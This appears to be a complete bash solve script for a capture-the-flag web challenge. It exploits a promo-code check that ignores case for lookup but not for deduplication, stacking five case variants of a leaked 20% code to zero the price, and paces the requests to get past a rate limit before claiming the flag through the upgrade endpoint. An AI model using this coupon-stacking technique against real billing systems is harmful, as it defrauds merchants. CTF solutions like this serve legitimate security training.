#!/usr/bin/env bash
# Klaud Code (BoroCTF web, 300) — full solve
# 1) legacy promo code KLAUD20OFF (20% off) leaked in the "ex. here" YouTube ad
#    on /about.html  (https://youtu.be/vDFLh16yJL8, on-screen at the end)
# 2) lookup is case-INSENSITIVE but the per-session dedup (active_codes) is
#    case-SENSITIVE -> stack 5 distinct case-variants = 100% off -> final_price 0
# 3) POST /api/billing/upgrade returns the flag
set -e
B="https://9zkv6e70cc16.boroctf.com"; J=$(mktemp)
curl -s -c "$J" "$B/api/billing/status" >/dev/null
for c in KLAUD20OFF klaud20off Klaud20off kLAUD20OFF KLAUD20Off; do
  sleep 2.3   # 2s per-session validation rate-limit
  curl -s -b "$J" -X POST "$B/api/billing/apply" \
       -H 'Content-Type: application/json' -d "{\"code\":\"$c\"}" >/dev/null
done
curl -s -b "$J" "$B/api/billing/status"; echo
curl -s -b "$J" -X POST "$B/api/billing/upgrade"; echo
rm -f "$J"
